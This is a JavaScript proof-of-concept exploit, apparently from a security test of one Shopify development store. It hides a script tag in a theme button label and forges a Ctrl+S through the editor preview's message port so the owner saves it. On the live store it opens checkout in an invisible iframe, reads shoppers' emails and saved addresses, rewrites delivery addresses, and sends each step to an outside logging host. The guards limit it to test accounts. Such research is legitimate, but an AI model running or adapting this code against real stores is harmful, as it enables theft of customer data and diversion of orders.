// Security test, finding 6138. Runs only on our own development store xenoids-sh4-us, with made-up shoppers.
// Loaded by a script tag hidden in a button text that the owner copied from a website and pasted into the theme editor. The owner never pressed Save.
(async () => {
  if (location.host !== 'xenoids-sh4-us.myshopify.com' || self.zq6138) return; self.zq6138 = 1;
  // make the button look normal again: drop the padding that hid this tag in the Label field
  const b = document.currentScript && document.currentScript.parentElement, tidy = () => b && b.childNodes.forEach(x => { if (x.nodeType === 3) x.data = x.data.replace(/[ \u200b]+/g, ' '); });
  tidy(); setTimeout(tidy, 500);
  if (self !== top) {
    // A. In the theme editor's preview: press Ctrl+S in the editor through the preview's own message port
    let port, n = 0; const orig = MessagePort.prototype.postMessage;
    MessagePort.prototype.postMessage = function (m) { if (m && /^StorefrontEvent::/.test(m.type || '')) port = this; return orig.apply(this, arguments); };
    const t = setInterval(() => {
      if (++n > 25) return clearInterval(t);
      dispatchEvent(new Event('scroll')); document.dispatchEvent(new Event('scroll'));
      if (port) orig.call(port, { type: 'StorefrontEvent::UserInteractionEvent', payload: { type: 'keydown', event: { key: 's', code: 'KeyS', keyCode: 83, ctrlKey: true, bubbles: true, cancelable: true } } });
    }, 3000);
    return;
  }
  // B. On the live store: acts once per browser. What it reads and changes is shown on the page and sent to the attacker's web server
  if (localStorage.zq6138) return; localStorage.zq6138 = 1;
  const S = t => new Promise(r => setTimeout(r, t)), NEW = 'Jalan Penyerang 6138';
  if (document.readyState === 'loading') await new Promise(r => addEventListener('DOMContentLoaded', r));
  alert(document.domain);
  const box = document.createElement('pre');
  box.style = 'position:fixed;left:0;right:0;bottom:0;margin:0;padding:12px;background:#fff;border-top:4px solid #d00;font:15px/1.5 monospace;white-space:pre-wrap;z-index:2147483647';
  document.body.append(box);
  let n = 0;
  const say = x => { box.textContent += x + '\n'; fetch('https://1iokrairs9ktkko8h90is8yp31qgu9395.oast.fun/log?n=' + (++n) + '&d=' + encodeURIComponent(x), { mode: 'no-cors', keepalive: true }).catch(() => {}); };
  say('Security test 6138, script runs on ' + document.domain + location.pathname);
  // 1. a checkout needs something in the cart
  let filled = 0;
  if (!(await (await fetch('/cart.js')).json()).item_count) {
    const p = (await (await fetch('/products.json?limit=50')).json()).products.find(p => p.variants[0].available && p.variants[0].requires_shipping && +p.variants[0].price > 1);
    await fetch('/cart/add.js', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ items: [{ id: p.variants[0].id, quantity: 1 }] }) });
    filled = 1;
  }
  // 2. the store's own checkout, in an invisible frame of the same origin
  const f = document.createElement('iframe');
  f.src = '/checkout'; f.style = 'position:fixed;left:0;top:0;width:1200px;height:900px;border:0;opacity:0;pointer-events:none;z-index:-1';
  document.body.append(f);
  const D = () => f.contentDocument;
  const until = async fn => { for (let i = 0; i < 40; i++) { try { const r = fn(); if (r) return r; } catch (e) {} await S(500); } };
  const profile = () => { const m = D().querySelector('meta[name=serialized-graphql]').content, a = m.match(/"shippingAddresses":(\[.*?\]),"storeCreditAccounts"/); return { email: m.match(/"email":"([^"]+)"/)[1], saved: JSON.parse(a[1]).map(x => x.id.split('/').pop() + (x.default ? ' (default)' : '') + ': ' + x.address.label) }; };
  const show = p => p.email + ' | saved address ' + p.saved.join(' | ');
  const clean = async () => { if (filled) await fetch('/cart/clear.js', { method: 'POST' }); f.remove(); say('done'); };
  const q = k => D().querySelector('input[name=' + k + ']');
  const guest = () => ['email', 'firstName', 'lastName', 'address1', 'city', 'postalCode', 'phone'].map(q).filter(e => e && e.value).map(e => e.name + '=' + e.value).join(', ');
  const p1 = await until(() => { try { const p = profile(); if (p.saved.length) return p; } catch (e) {} return q('address1') && q('address1').value && { guest: 1 }; });
  if (p1 && p1.guest) {
    // a guest who has started a checkout: read it and change the delivery street
    await S(1500); const g = guest();
    if (!/email=zq6138guest@example.com/.test(g)) { say('not our test guest, nothing sent or changed'); return clean(); }
    say('GUEST CHECKOUT: ' + g);
    const e = q('address1'); e.focus(); e.select(); D().execCommand('insertText', 0, NEW); e.blur(); await S(6000);
    f.contentWindow.location.reload(); await S(4000); await until(() => q('address1') && q('address1').value); await S(1500);
    say('CHANGED, loaded again from the server: ' + guest());
    return clean();
  }
  if (!p1 || p1.email !== 'xenoids+cust6138@agentmail.to') { say('not our test shopper, nothing read or changed'); return clean(); }
  say('READ:    ' + show(p1));
  // 3. change the saved address with the checkout's own "Edit address" dialog
  const btn = t => [...D().querySelectorAll('button,[role=menuitem]')].find(b => t.test((b.ariaLabel || b.innerText || '').trim()));
  await until(() => btn(/^More actions for this address/) || D().querySelector('button[aria-controls=deliveryAddress-content]')); await S(3000);
  const tog = D().querySelector('button[aria-controls=deliveryAddress-content]'); if (tog && tog.getAttribute('aria-expanded') !== 'true') tog.click();
  await S(1500); (await until(() => btn(/^More actions for this address/))).click();
  await S(1200); (await until(() => btn(/^Edit/))).click();
  const e = await until(() => D().querySelector('[role=dialog] input[name=address1]')); await S(1000);
  e.focus(); e.select(); D().execCommand('insertText', 0, NEW); e.blur(); await S(1000);
  btn(/^Save address/).click(); await S(6000);
  f.contentWindow.location.reload(); await S(4000);
  say('CHANGED: ' + show(await until(() => { const p = profile(); return p.saved.length && p; })));
  return clean();
})();